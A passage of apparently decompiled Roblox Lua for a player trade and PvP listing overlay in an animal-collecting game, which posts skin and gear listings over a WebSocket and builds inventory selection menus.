		local v726 = "local_skin_" .. tostring(os.time()) .. "_" .. tostring(math.random(10000, 99999))

		t1.cachedAnimalAssets[v726] = true

		local t33 = {
			userId = LocalPlayer.UserId,
			username = LocalPlayer.Name,
			animal = p138,
			status = "looking",
			animalDisplayName = "✨ " .. p138 .. " (Skin)",
			rarity = "Skin",
			genText = "🌟 Skin",
			mutation = "None",
			traits = "None",
			type = "skin",
			timestamp = os.time()
		}

		table.insert(t1.tradeListings, 1, {
			id = v726,
			userId = LocalPlayer.UserId,
			username = LocalPlayer.Name,
			animal = p138,
			status = "looking",
			animalDisplayName = "✨ " .. p138 .. " (Skin)",
			rarity = "Skin",
			genText = "🌟 Skin",
			mutation = "None",
			traits = "None",
			timestamp = os.time()
		})

		if #t1.tradeListings > 24 then
			table.remove(t1.tradeListings)
		end

		if not t1.isInterfacePaused and t1.isTradeFinderOpen and t1.parent12 then
			updateTradePlayersListIncremental()
		end

		local Send = t1.socketConnection.Send or t1.socketConnection.send

		if not Send then
			showNotification("❌ Error", "WebSocket does not support sending", 3, true)
			t1.cachedAnimalAssets[v726] = nil

			return false
		end

		local json = HttpService:JSONEncode({
			type = "new_trade",
			data = t33
		})
		local ok, result = pcall(function()
			Send(t1.socketConnection, json)
		end)

		if ok then
			t1.cachedAnimalAssets[v726] = nil
			showNotification("✅ Skin Publicada", string.format("%s added to the Trades list", p138), 2)

			return true
		end

		showNotification("❌ Error", "Failed to send: " .. tostring(result), 3, true)
		t1.cachedAnimalAssets[v726] = nil

		return false
	end
end

do
	sendGearToPvPAPI = function(p139)
		if not t1.tryBeginListing() then
			return false
		end

		if t1.isPremiumUsername(LocalPlayer.Name) then
			t1.rememberPremiumListing(LocalPlayer.Name)
		end

		if not t1.isSocketConnected then
			showNotification("❌ WebSocket Error", "No server connection", 3, true)

			return false
		end

		local t34 = {
			userId = LocalPlayer.UserId,
			username = LocalPlayer.Name,
			animal = p139,
			animalDisplayName = " " .. p139 .. " ",
			rarity = " ",
			genText = " ",
			mutation = "None",
			traits = "None",
			type = "gear",
			timestamp = os.time()
		}

		table.insert(t1.pvpListings, 1, {
			id = "pending_gear_" .. tostring(os.time()) .. "_" .. tostring(math.random(10000, 99999)),
			userId = LocalPlayer.UserId,
			username = LocalPlayer.Name,
			animal = p139,
			animalDisplayName = " " .. p139 .. " ",
			rarity = " ",
			genText = " ",
			mutation = "None",
			traits = "None",
			type = "gear",
			timestamp = os.time()
		})

		if #t1.pvpListings > 24 then
			table.remove(t1.pvpListings)
		end

		if not t1.isInterfacePaused and t1.isPvpFinderOpen and t1.parent11 then
			updatePlayersListIncremental()
		end

		local Send = t1.socketConnection.Send or t1.socketConnection.send

		if not Send then
			showNotification("❌ Error", "WebSocket does not support sending", 3, true)

			return false
		end

		local json = HttpService:JSONEncode({
			type = "new_duel",
			data = t34
		})
		local ok, result = pcall(function()
			Send(t1.socketConnection, json)
		end)

		if ok then
			showNotification("✅ Gear Publicado", string.format("%s added to the PvP list", p139), 2)

			return true
		end

		showNotification("❌ Error", "Failed to send: " .. tostring(result), 3, true)

		return false
	end
end

sendGearToTradeAPI = function(p140)
	if not t1.tryBeginListing() then
		return false
	end

	if t1.isPremiumUsername(LocalPlayer.Name) then
		t1.rememberPremiumListing(LocalPlayer.Name)
	end

	if not t1.isSocketConnected then
		showNotification("❌ WebSocket Error", "No server connection", 3, true)

		return false
	end

	local v737 = "local_gear_" .. tostring(os.time()) .. "_" .. tostring(math.random(10000, 99999))

	t1.cachedAnimalAssets[v737] = true

	local t35 = {
		userId = LocalPlayer.UserId,
		username = LocalPlayer.Name,
		animal = p140,
		status = "looking",
		animalDisplayName = " " .. p140 .. " ",
		rarity = "Gear",
		genText = "",
		mutation = "None",
		traits = "None",
		type = "gear",
		timestamp = os.time()
	}

	table.insert(t1.tradeListings, 1, {
		id = v737,
		userId = LocalPlayer.UserId,
		username = LocalPlayer.Name,
		animal = p140,
		status = "looking",
		animalDisplayName = " " .. p140 .. " ",
		rarity = "Gear",
		genText = " Gear",
		mutation = "None",
		traits = "None",
		type = "gear",
		timestamp = os.time()
	})

	if #t1.tradeListings > 24 then
		table.remove(t1.tradeListings)
	end

	if not t1.isInterfacePaused and t1.isTradeFinderOpen and t1.parent12 then
		updateTradePlayersListIncremental()
	end

	local Send = t1.socketConnection.Send or t1.socketConnection.send

	if not Send then
		showNotification("❌ Error", "WebSocket does not support sending", 3, true)
		t1.cachedAnimalAssets[v737] = nil

		return false
	end

	local json = HttpService:JSONEncode({
		type = "new_trade",
		data = t35
	})
	local ok, result = pcall(function()
		Send(t1.socketConnection, json)
	end)

	if ok then
		t1.cachedAnimalAssets[v737] = nil
		showNotification("✅ Gear Publicado", string.format("%s added to the list de Trades", p140), 2)

		return true
	end

	showNotification("❌ Error", "Failed to send: " .. tostring(result), 3, true)
	t1.cachedAnimalAssets[v737] = nil

	return false
end
t1.collectVisiblePlotAnimals = function(p141)
	local Debris = workspace:FindFirstChild("Debris")

	if not Debris then
		return {}
	end

	local t36 = {}

	for _, child in pairs(Debris:GetChildren()) do
		if child.Name == "FastOverheadTemplate" then
			local AnimalOverhead = child:FindFirstChild("AnimalOverhead")

			if AnimalOverhead then
				local Generation = AnimalOverhead:FindFirstChild("Generation")
				local DisplayName = AnimalOverhead:FindFirstChild("DisplayName")

				if DisplayName and DisplayName:IsA("TextLabel") then
					local Text = DisplayName.Text or ""
					local v751 = string.gsub(string.lower(Text), "%s+", "")
					local v752 = string.gsub(string.lower(p141), "%s+", "")

					if string.find(v751, v752) or string.find(v752, v751) then
						local s5 = ""

						if Generation and Generation:IsA("TextLabel") then
							s5 = Generation.Text or ""
						end

						table.insert(t36, {
							Generation = s5,
							DisplayName = Text,
							OriginalName = p141
						})
					end
				end
			end
		end
	end

	return t36
end
showAnimalSelectionMenuForChat = function(p142, p143)
	if t1.isPvpFinderOpen and t1.parent11 then
		t1.parent11:Destroy()
		t1.parent11 = nil
		t1.isPvpFinderOpen = false
	end

	if t1.isTradeFinderOpen and t1.parent12 then
		t1.parent12:Destroy()
		t1.parent12 = nil
		t1.isTradeFinderOpen = false
	end

	local t37 = {
		Aquatic = "rbxassetid://100987404805977",
		["Bunny Basket"] = "rbxassetid://103854752453800",
		Candy = "rbxassetid://95295980395057",
		Christmas = "rbxassetid://82581266228221",
		Cursed = "rbxassetid://103442397385310",
		Cyber = "rbxassetid://70704569365791",
		Diamond = "rbxassetid://129081602059395",
		Divine = "rbxassetid://123619895457714",
		Easter = "rbxassetid://101004973484528",
		Galaxy = "rbxassetid://106862562813227",
		Gingerbread = "rbxassetid://85315107374050",
		Gold = "rbxassetid://80252148814852",
		Halloween = "rbxassetid://78069578479722",
		Headless = "rbxassetid://127794717088326",
		["John Pork"] = "rbxassetid://103526057900666",
		Lava = "rbxassetid://97577086368828",
		Lucky = "rbxassetid://99633507283702",
		Meowl = "rbxassetid://106055459107464",
		["Pot of Gold"] = "rbxassetid://104285709377050",
		Radioactive = "rbxassetid://102411245785930",
		Rainbow = "rbxassetid://131742943178952",
		Octo = "rbxassetid://117203223532989",
		Rose = "rbxassetid://87697470314885",
		Skibidi = "rbxassetid://115813831981880",
		Spyder = "rbxassetid://119443420474301",
		Strawberry = "rbxassetid://121254385285365",
		Summer = "rbxassetid://121389162032475",
		Taco = "rbxassetid://109613830616820",
		Valentines = "rbxassetid://72064872429166",
		YinYang = "rbxassetid://123280721293513"
	}
	local t38 = {}
	local ok, result = pcall(function()
	end)

	if ok and result then
		local u758 = false
		local Index

		pcall(function()
			Index = require(t1.ReplicatedStorage3.Datas.Index)
			u758 = true
		end)

		if u758 and Index then
			for k in pairs(Index) do
				if t37[k] then
					local u761 = false

					pcall(function()
						u761 = t1.BaseSkins.Owns(result, k)
					end)

					if u761 then
						table.insert(t38, {
							name = k,
							image = t37[k]
						})
					end
				end
			end
		end
	end

	local ScreenGui = Instance.new("ScreenGui")

	ScreenGui.Name = "ChatAnimalSelectionGUI"
	ScreenGui.Parent = t1.zlChat
	ScreenGui.ResetOnSpawn = false

	local Frame = Instance.new("Frame")

	Frame.Size = UDim2.new(1, 0, 1, 0)
	Frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	Frame.BackgroundTransparency = 0.6
	Frame.Parent = ScreenGui

	local TextLabel = Instance.new("TextLabel")

	TextLabel.Size = UDim2.new(1, 0, 0, 50)
	TextLabel.Position = UDim2.new(0, 0, 0, 0)
	TextLabel.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
	TextLabel.BackgroundTransparency = 0.2
	TextLabel.Text = "🎴 Selecciona para " .. p143
	TextLabel.TextColor3 = Color3.fromRGB(100, 200, 255)
	TextLabel.TextSize = 14
	TextLabel.Font = Enum.Font.GothamBold
	TextLabel.Parent = Frame

	local ScrollingFrame = Instance.new("ScrollingFrame")

	ScrollingFrame.Size = UDim2.new(0.8, 0, 0.7, 0)
	ScrollingFrame.Position = UDim2.new(0.5, 0, 0.55, 0)
	ScrollingFrame.AnchorPoint = Vector2.new(0.5, 0.5)
	ScrollingFrame.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
	ScrollingFrame.BackgroundTransparency = 0.3
	ScrollingFrame.BorderSizePixel = 0
	ScrollingFrame.ScrollBarThickness = 6
	ScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, 0)
	ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
	ScrollingFrame.Parent = Frame

	local UIGridLayout = Instance.new("UIGridLayout")

	UIGridLayout.CellSize = UDim2.new(0.23, 0, 0, 185)
	UIGridLayout.CellPadding = UDim2.new(0.02, 0, 0.02, 0)
	UIGridLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
	UIGridLayout.SortOrder = Enum.SortOrder.LayoutOrder
	UIGridLayout.Parent = ScrollingFrame

	local UIPadding = Instance.new("UIPadding")

	UIPadding.PaddingTop = UDim.new(0, 10)
	UIPadding.Parent = ScrollingFrame

	local function createFrame(p144, p145, p146, p147)
		local Frame2 = Instance.new("Frame")

		Frame2.BackgroundTransparency = 1
		Frame2.LayoutOrder = p147
		Frame2.Parent = p146

		local Frame3 = Instance.new("Frame")

		Frame3.Size = UDim2.new(1, 0, 0.75, 0)
		Frame3.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
		Frame3.BackgroundTransparency = 0.3
		Frame3.BorderSizePixel = 1
		Frame3.BorderColor3 = Color3.fromRGB(80, 80, 80)
		Frame3.Parent = Frame2

		local UICorner = Instance.new("UICorner")

		UICorner.CornerRadius = UDim.new(0, 8)
		UICorner.Parent = Frame3

		local ImageLabel = Instance.new("ImageLabel")

		ImageLabel.Size = UDim2.new(0.8, 0, 0.8, 0)
		ImageLabel.Position = UDim2.new(0.5, 0, 0.5, 0)
		ImageLabel.AnchorPoint = Vector2.new(0.5, 0.5)
		ImageLabel.BackgroundTransparency = 1
		ImageLabel.Image = p145
		ImageLabel.ScaleType = Enum.ScaleType.Fit
		ImageLabel.Parent = Frame3

		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Size = UDim2.new(1, 0, 0, 25)
		TextLabel2.Position = UDim2.new(0, 0, 0.78, 0)
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.Text = "✨ " .. p144
		TextLabel2.TextColor3 = Color3.fromRGB(255, 100, 255)
		TextLabel2.TextSize = 11
		TextLabel2.Font = Enum.Font.GothamBold
		TextLabel2.TextXAlignment = Enum.TextXAlignment.Center
		TextLabel2.TextTruncate = Enum.TextTruncate.AtEnd
		TextLabel2.Parent = Frame2

		local TextButton = Instance.new("TextButton")

		TextButton.Size = UDim2.new(0.8, 0, 0.18, 0)
		TextButton.Position = UDim2.new(0.5, 0, 0.88, 0)
		TextButton.AnchorPoint = Vector2.new(0.5, 0.5)
		TextButton.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
		TextButton.Text = "💬 SEND TO CHAT"
		TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
		TextButton.Font = Enum.Font.GothamBold
		TextButton.TextScaled = true
		TextButton.Parent = Frame2

		local UICorner2 = Instance.new("UICorner")

		UICorner2.CornerRadius = UDim.new(0, 6)
		UICorner2.Parent = TextButton
		TextButton.MouseButton1Click:Connect(function()
			TextButton.Text = "✅ ENVIADO!"
			TextButton.BackgroundColor3 = Color3.fromRGB(40, 167, 69)

			local v776 = t1.entries9[p142]

			if v776 and v776.Parent then
				local t39 = {
					animal = p144,
					displayName = "✨ " .. p144 .. " (Skin)",
					rarity = "Skin",
					genText = "🌟 Skin",
					mutation = "None",
					traits = "None",
					userId = LocalPlayer.UserId,
					username = LocalPlayer.Name
				}
				local v778 = getChatCallback(v776)

				if v778 then
					v778(t39)
					showNotification("✅ Enviado", "Skin compartida con " .. p143, 2)
				else
					print("❌ ERROR: sendCard es nil - callback no encontrado")
					showNotification("❌ Error", "Could not enviar la tarjeta", 3, true)
				end
			end

			task.wait(0.5)

			if ScreenGui and ScreenGui.Parent then
				ScreenGui:Destroy()
			end

			local v779 = t1.entries9[p142]

			if v779 then
				v779.Visible = true
			end
		end)

		return Frame2
	end
	local function createFrame2(p148, p149, p150)
		if not p148:IsA("Model") then
			return
		end

		local Frame2 = Instance.new("Frame")

		Frame2.BackgroundTransparency = 1
		Frame2.LayoutOrder = p150
		Frame2.Parent = p149

		local ViewportFrame = Instance.new("ViewportFrame")

		ViewportFrame.Size = UDim2.new(1, 0, 0.75, 0)
		ViewportFrame.BackgroundTransparency = 1
		ViewportFrame.BorderSizePixel = 0
		ViewportFrame.Parent = Frame2

		local TextButton = Instance.new("TextButton")

		TextButton.Name = "SendToChatButton"
		TextButton.Size = UDim2.new(0.8, 0, 0.18, 0)
		TextButton.Position = UDim2.new(0.5, 0, 0.88, 0)
		TextButton.AnchorPoint = Vector2.new(0.5, 0.5)
		TextButton.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
		TextButton.Text = "💬 SEND TO CHAT"
		TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
		TextButton.Font = Enum.Font.GothamBold
		TextButton.TextScaled = true
		TextButton.Parent = Frame2

		local UICorner = Instance.new("UICorner")

		UICorner.CornerRadius = UDim.new(0, 6)
		UICorner.Parent = TextButton

		local WorldModel = Instance.new("WorldModel")

		WorldModel.Parent = ViewportFrame

		local Camera = Instance.new("Camera")

		Camera.FieldOfView = 70
		Camera.Parent = ViewportFrame
		ViewportFrame.CurrentCamera = Camera

		local clone = p148:Clone()

		clone:PivotTo(CFrame.new(0, 0, 0) * CFrame.Angles(0, math.rad(180), 0))
		clone.Parent = WorldModel

		local Humanoid = p148:FindFirstChildOfClass("Humanoid") or p148:FindFirstChildOfClass("AnimationController")
		local Humanoid2 = clone:FindFirstChildOfClass("Humanoid") or clone:FindFirstChildOfClass("AnimationController")

		if Humanoid and Humanoid2 then
			task.spawn(function()
				local Animator = Humanoid2:FindFirstChildOfClass("Animator") or Instance.new("Animator", Humanoid2)

				RunService.Heartbeat:Wait()

				for _, v in pairs(Humanoid:GetPlayingAnimationTracks()) do
					local v793 = Animator:LoadAnimation(v.Animation)

					v793.Looped = true
					v793:Play()
					v793.TimePosition = v.TimePosition
				end
			end)
		end

		local _, v795 = clone:GetBoundingBox()

		Camera.CFrame = CFrame.new(Vector3.new(0, v795.Y / 2, math.max(v795.X, v795.Y, v795.Z) * 1.3), Vector3.new(0, v795.Y / 2, 0))

		local TextButton2 = Instance.new("TextButton")

		TextButton2.Size = UDim2.new(1, 0, 1, 0)
		TextButton2.BackgroundTransparency = 1
		TextButton2.Text = ""
		TextButton2.Parent = ViewportFrame

		local tweenInfo = TweenInfo.new(0.3, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
		local u798
		local tween
		local u800

		TextButton2.Activated:Connect(function()
			if u798 == Camera then
				TweenService:Create(Camera, tweenInfo, {
					FieldOfView = 70
				}):Play()
				TextButton.Visible = false
				u798 = nil
			else
				if u798 then
					tween:Play()

					if u800 then
						u800.Visible = false
					end
				end

				TweenService:Create(Camera, tweenInfo, {
					FieldOfView = 45
				}):Play()
				TextButton.Visible = true
				u798 = Camera
				tween = TweenService:Create(Camera, tweenInfo, {
					FieldOfView = 70
				})
				u800 = TextButton
			end
		end)
		TextButton.MouseButton1Click:Connect(function()
			local v801 = t1.collectAnimalListingData(p148.Name)

			if v801 then
				TextButton.Text = "✅ ENVIADO!"
				TextButton.BackgroundColor3 = Color3.fromRGB(40, 167, 69)

				local v802 = t1.entries9[p142]

				if v802 and v802.Parent then
					local t40 = {
						animal = v801.modelName,
						displayName = v801.name,
						rarity = v801.rarity,
						genText = v801.genText,
						mutation = v801.mutation,
						traits = v801.traits,
						userId = LocalPlayer.UserId,
						username = LocalPlayer.Name
					}
					local v804 = getChatCallback(v802)

					if v804 then
						v804(t40)
						showNotification("✅ Enviado", "Animal compartido con " .. p143, 2)
					else
						print("❌ ERROR: sendCard es nil - callback no encontrado")
						showNotification("❌ Error", "Could not enviar la tarjeta", 3, true)
					end
				end
			end

			task.wait(0.5)

			if ScreenGui and ScreenGui.Parent then
				ScreenGui:Destroy()
			end

			local v805 = t1.entries9[p142]

			if v805 then
				v805.Visible = true
			end
		end)

		return Frame2
	end

	local n7 = 1

	for _, v in ipairs(t38) do
		createFrame(v.name, v.image, ScrollingFrame, n7)
		n7 += 1
	end

	local v809 = findPlayerPlot(LocalPlayer.Name)
	local t41 = {
		FriendPanel = true,
		CashPad = true,
		Cash = true,
		PlotSign = true,
		Plotsign = true,
		Model = true
	}

	if v809 then
		local n8 = 0

		for _, child in ipairs(v809:GetChildren()) do
			if child:IsA("Model") and not t41[child.Name] then
				createFrame2(child, ScrollingFrame, n7)
				n7 += 1
				n8 += 1
			end
		end

		if n8 == 0 and #t38 == 0 then
			local TextLabel2 = Instance.new("TextLabel")

			TextLabel2.Size = UDim2.new(1, 0, 0, 50)
			TextLabel2.Position = UDim2.new(0, 0, 0.5, -25)
			TextLabel2.Text = "No se encontraron animales o skins en tu inventario"
			TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
			TextLabel2.TextSize = 14
			TextLabel2.BackgroundTransparency = 1
			TextLabel2.Parent = ScrollingFrame
		end
	elseif #t38 == 0 then
		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Size = UDim2.new(1, 0, 0, 50)
		TextLabel2.Position = UDim2.new(0, 0, 0.5, -25)
		TextLabel2.Text = "Your plot was not found"
		TextLabel2.TextColor3 = Color3.fromRGB(255, 100, 100)
		TextLabel2.TextSize = 14
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.Parent = ScrollingFrame
	end

	local TextButton = Instance.new("TextButton")

	TextButton.Size = UDim2.new(0, 40, 0, 40)
	TextButton.Position = UDim2.new(1, -50, 0, 10)
	TextButton.Text = "X"
	TextButton.TextColor3 = Color3.new(1, 1, 1)
	TextButton.TextSize = 20
	TextButton.Font = Enum.Font.GothamBold
	TextButton.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
	TextButton.BorderSizePixel = 0
	TextButton.ZIndex = 100
	TextButton.Parent = Frame

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 8)
	UICorner.Parent = TextButton
	TextButton.MouseButton1Click:Connect(function()
		if ScreenGui and ScreenGui.Parent then
			ScreenGui:Destroy()
		end

		local v818 = t1.entries9[p142]

		if v818 then
			v818.Visible = true
		end
	end)
end
t1.showPlotInventoryWindow = function(p151)
	pcall(function()
		if t1.fua8 and t1.fua8.main then
			t1.fua8.main.Visible = false
			t1.fua8.mainVisible = false
		end
	end)

	local v819 = getPlayerOwnedSkinsFromGUI()

	getPlayerOwnedSkinsFromGUI(true)

	local ScreenGui = Instance.new("ScreenGui")

	ScreenGui.Name = "PlotInventoryGUI"
	ScreenGui.Parent = t1.zlChat
	ScreenGui.ResetOnSpawn = false
	ScreenGui.IgnoreGuiInset = true
	ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

	local Frame = Instance.new("Frame")

	Frame.Name = "Backdrop"
	Frame.Size = UDim2.new(1, 0, 1, 0)
	Frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	Frame.BackgroundTransparency = 0.45
	Frame.BorderSizePixel = 0
	Frame.ZIndex = 50
	Frame.Parent = ScreenGui

	local Frame2 = Instance.new("Frame")

	Frame2.Name = "Shell"
	Frame2.AnchorPoint = Vector2.new(0.5, 0.5)
	Frame2.Size = UDim2.new(0.72, 0, 0.78, 0)
	Frame2.Position = UDim2.new(0.5, 0, 0.5, 0)
	Frame2.BackgroundColor3 = Color3.fromRGB(32, 30, 38)
	Frame2.BackgroundTransparency = 0.05
	Frame2.BorderSizePixel = 0
	Frame2.ZIndex = 60
	Frame2.Parent = ScreenGui

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 14)
	UICorner.Parent = Frame2

	local UIStroke = Instance.new("UIStroke")

	UIStroke.Color = Color3.fromRGB(220, 55, 65)
	UIStroke.Thickness = 1.4
	UIStroke.Transparency = 0.35
	UIStroke.Parent = Frame2

	local Frame3 = Instance.new("Frame")

	Frame3.Size = UDim2.new(1, 0, 0, 48)
	Frame3.BackgroundColor3 = Color3.fromRGB(42, 40, 50)
	Frame3.BackgroundTransparency = 0.1
	Frame3.BorderSizePixel = 0
	Frame3.ZIndex = 61
	Frame3.Parent = Frame2

	local UICorner2 = Instance.new("UICorner")

	UICorner2.CornerRadius = UDim.new(0, 14)
	UICorner2.Parent = Frame3

	local TextLabel = Instance.new("TextLabel")

	TextLabel.Size = UDim2.new(1, -60, 1, 0)
	TextLabel.Position = UDim2.new(0, 16, 0, 0)
	TextLabel.BackgroundTransparency = 1
	TextLabel.Text = p151 and "POST BRAINROT · TRADE" or "POST BRAINROT · DUELS"
	TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
	TextLabel.Font = Enum.Font.GothamBlack
	TextLabel.TextSize = 16
	TextLabel.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel.ZIndex = 62
	TextLabel.Parent = Frame3

	local ScrollingFrame = Instance.new("ScrollingFrame")

	ScrollingFrame.Size = UDim2.new(1, -20, 1, -64)
	ScrollingFrame.Position = UDim2.new(0, 10, 0, 54)
	ScrollingFrame.BackgroundColor3 = Color3.fromRGB(28, 26, 34)
	ScrollingFrame.BackgroundTransparency = 0.2
	ScrollingFrame.BorderSizePixel = 0
	ScrollingFrame.ScrollBarThickness = 6
	ScrollingFrame.ScrollBarImageColor3 = Color3.fromRGB(220, 45, 55)
	ScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, 0)
	ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
	ScrollingFrame.ZIndex = 61
	ScrollingFrame.Parent = Frame2

	local UICorner3 = Instance.new("UICorner")

	UICorner3.CornerRadius = UDim.new(0, 10)
	UICorner3.Parent = ScrollingFrame

	local UIGridLayout = Instance.new("UIGridLayout")

	UIGridLayout.CellSize = UDim2.new(0.23, 0, 0, 185)
	UIGridLayout.CellPadding = UDim2.new(0.02, 0, 0.02, 0)
	UIGridLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
	UIGridLayout.SortOrder = Enum.SortOrder.LayoutOrder
	UIGridLayout.Parent = ScrollingFrame

	local UIPadding = Instance.new("UIPadding")

	UIPadding.PaddingTop = UDim.new(0, 10)
	UIPadding.Parent = ScrollingFrame

	local function createFrame(p152, p153, p154, p155)
		local Frame4 = Instance.new("Frame")

		Frame4.BackgroundTransparency = 1
		Frame4.LayoutOrder = p155
		Frame4.Parent = p154

		local Frame5 = Instance.new("Frame")

		Frame5.Size = UDim2.new(1, 0, 0.75, 0)
		Frame5.BackgroundColor3 = Color3.fromRGB(48, 48, 58)
		Frame5.BackgroundTransparency = 0.05
		Frame5.BorderSizePixel = 0
		Frame5.Parent = Frame4

		local UICorner4 = Instance.new("UICorner")

		UICorner4.CornerRadius = UDim.new(0, 10)
		UICorner4.Parent = Frame5

		local UIStroke2 = Instance.new("UIStroke")

		UIStroke2.Color = Color3.fromRGB(90, 90, 110)
		UIStroke2.Thickness = 1
		UIStroke2.Transparency = 0.35
		UIStroke2.Parent = Frame5

		local ImageLabel = Instance.new("ImageLabel")

		ImageLabel.Size = UDim2.new(0.8, 0, 0.8, 0)
		ImageLabel.Position = UDim2.new(0.5, 0, 0.5, 0)
		ImageLabel.AnchorPoint = Vector2.new(0.5, 0.5)
		ImageLabel.BackgroundTransparency = 1
		ImageLabel.Image = p153
		ImageLabel.ScaleType = Enum.ScaleType.Fit
		ImageLabel.Parent = Frame5

		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Size = UDim2.new(1, -4, 0, 25)
		TextLabel2.Position = UDim2.new(0, 2, 0.76, 0)
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.Text = tostring(p152)
		TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
		TextLabel2.TextSize = 12
		TextLabel2.Font = Enum.Font.GothamBold
		TextLabel2.TextXAlignment = Enum.TextXAlignment.Center
		TextLabel2.TextTruncate = Enum.TextTruncate.AtEnd
		TextLabel2.Parent = Frame4

		local TextButton = Instance.new("TextButton")

		TextButton.Size = UDim2.new(0.85, 0, 0.16, 0)
		TextButton.Position = UDim2.new(0.5, 0, 0.9, 0)
		TextButton.AnchorPoint = Vector2.new(0.5, 0.5)
		TextButton.BackgroundColor3 = Color3.fromRGB(200, 45, 55)

		local v840, v841, v842 = t1.canPublishListing()

		if v840 then
			TextButton.Text = p151 and "📦 OFFER" or "⚔️ ADD"
		else
			TextButton.Text = string.format("⏳ %d:%02d", v841, v842)
		end

		TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
		TextButton.Font = Enum.Font.GothamBold
		TextButton.TextScaled = true
		TextButton.Parent = Frame4

		local UICorner5 = Instance.new("UICorner")

		UICorner5.CornerRadius = UDim.new(0, 6)
		UICorner5.Parent = TextButton
		task.spawn(function()
			if TextButton and TextButton.Parent then
				repeat
					local v844, v845, v846 = t1.canPublishListing()

					if v844 then
						if TextButton.Text ~= (p151 and "📦 OFFER" or "⚔️ ADD") then
							TextButton.Text = p151 and "📦 OFFER" or "⚔️ ADD"
							TextButton.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
						end
					else
						TextButton.Text = string.format("⏳ %d:%02d", v845, v846)
						TextButton.BackgroundColor3 = Color3.fromRGB(0, 145, 220)
					end

					task.wait(1)
				until not TextButton or not TextButton.Parent
			end
		end)
		TextButton.MouseButton1Click:Connect(function()
			local v847, v848, v849 = t1.canPublishListing()

			if not v847 then
				showNotification("⏳ Global cooldown", string.format("Wait %d:%02d before adding another item", v848, v849), 3)

				return
			end

			TextButton.Text = p151 and "✅ OFFERED!" or "✅ ADDED!"
			TextButton.BackgroundColor3 = Color3.fromRGB(40, 167, 69)
			showNotification("✨ Skin added", "Added: " .. p152, 2)
			task.spawn(function()
				if p151 then
					sendSkinToTradeAPI(p152)
				else
					sendSkinToPvPAPI(p152)
				end
			end)
			task.wait(0.5)

			if not ScreenGui or not ScreenGui.Parent then
				task.wait(0.5)

				if p151 then
					openTradeFinder()
				else
					openPvPFinder()
				end

				return
			end

			ScreenGui:Destroy()
			task.wait(0.5)

			if p151 then
				openTradeFinder()

				return
			end

			openPvPFinder()
		end)

		return Frame4
	end
	local function createFrame2(p156, p157, p158, p159)
		local Frame4 = Instance.new("Frame")

		Frame4.BackgroundTransparency = 1
		Frame4.LayoutOrder = p159
		Frame4.Parent = p158

		local Frame5 = Instance.new("Frame")

		Frame5.Size = UDim2.new(1, 0, 0.75, 0)
		Frame5.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
		Frame5.BackgroundTransparency = 0.3
		Frame5.BorderSizePixel = 1
		Frame5.BorderColor3 = Color3.fromRGB(80, 80, 80)
		Frame5.Parent = Frame4

		local UICorner4 = Instance.new("UICorner")

		UICorner4.CornerRadius = UDim.new(0, 8)
		UICorner4.Parent = Frame5

		local ImageLabel = Instance.new("ImageLabel")

		ImageLabel.Size = UDim2.new(0.8, 0, 0.8, 0)
		ImageLabel.Position = UDim2.new(0.5, 0, 0.5, 0)
		ImageLabel.AnchorPoint = Vector2.new(0.5, 0.5)
		ImageLabel.BackgroundTransparency = 1
		ImageLabel.Image = p157
		ImageLabel.ScaleType = Enum.ScaleType.Fit
		ImageLabel.Parent = Frame5

		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Size = UDim2.new(1, 0, 0, 25)
		TextLabel2.Position = UDim2.new(0, 0, 0.78, 0)
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.Text = " " .. p156
		TextLabel2.TextColor3 = Color3.fromRGB(100, 200, 255)
		TextLabel2.TextSize = 10
		TextLabel2.Font = Enum.Font.GothamBold
		TextLabel2.TextXAlignment = Enum.TextXAlignment.Center
		TextLabel2.TextTruncate = Enum.TextTruncate.AtEnd
		TextLabel2.Parent = Frame4

		local TextButton = Instance.new("TextButton")

		TextButton.Size = UDim2.new(0.8, 0, 0.18, 0)
		TextButton.Position = UDim2.new(0.5, 0, 0.88, 0)
		TextButton.AnchorPoint = Vector2.new(0.5, 0.5)
		TextButton.BackgroundColor3 = Color3.fromRGB(0, 0, 0)

		local v857, v858, v859 = t1.canPublishListing()

		if v857 then
			TextButton.Text = p151 and "📦 OFFER" or "⚔️ ADD"
		else
			TextButton.Text = string.format("⏳ %d:%02d", v858, v859)
		end

		TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
		TextButton.Font = Enum.Font.GothamBold
		TextButton.TextScaled = true
		TextButton.Parent = Frame4

		local UICorner5 = Instance.new("UICorner")

		UICorner5.CornerRadius = UDim.new(0, 6)
		UICorner5.Parent = TextButton
		task.spawn(function()
			if TextButton and TextButton.Parent then
				repeat
					local v861, v862, v863 = t1.canPublishListing()

					if v861 then
